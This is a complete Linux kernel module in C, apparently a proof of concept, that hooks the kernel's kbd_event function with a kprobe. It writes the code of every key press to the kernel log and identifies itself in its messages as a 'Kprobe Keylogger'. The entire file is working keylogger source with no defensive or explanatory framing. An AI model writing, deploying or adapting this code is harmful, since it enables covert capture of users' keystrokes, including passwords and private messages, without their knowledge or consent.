#include <linux/kernel.h>
#include <linux/module.h>
#include <linux/kprobes.h>
#include <linux/input.h>
static struct kprobe kp = {
    .symbol_name = "kbd_event",
};
static int handler_pre(struct kprobe *p, struct pt_regs *regs) {
    unsigned int type = regs->si;
    unsigned int code = regs->dx;
    int value = regs->cx;
    if (type == EV_KEY && value == 1) { 
        printk(KERN_INFO "KPROBE_KEY: %d\n", code);
    }
    return 0;
}
static int __init kprobe_init(void) {
    kp.pre_handler = handler_pre;
    int ret = register_kprobe(&kp);
    if (ret < 0) {
        printk(KERN_ERR "register_kprobe failed, returned %d\n", ret);
        return ret;
    }
    printk(KERN_INFO "Kprobe Keylogger loaded on kbd_event\n");
    return 0;
}
static void __exit kprobe_exit(void) {
    unregister_kprobe(&kp);
    printk(KERN_INFO "Kprobe Keylogger unloaded\n");
}
module_init(kprobe_init);
module_exit(kprobe_exit);
MODULE_LICENSE("GPL");
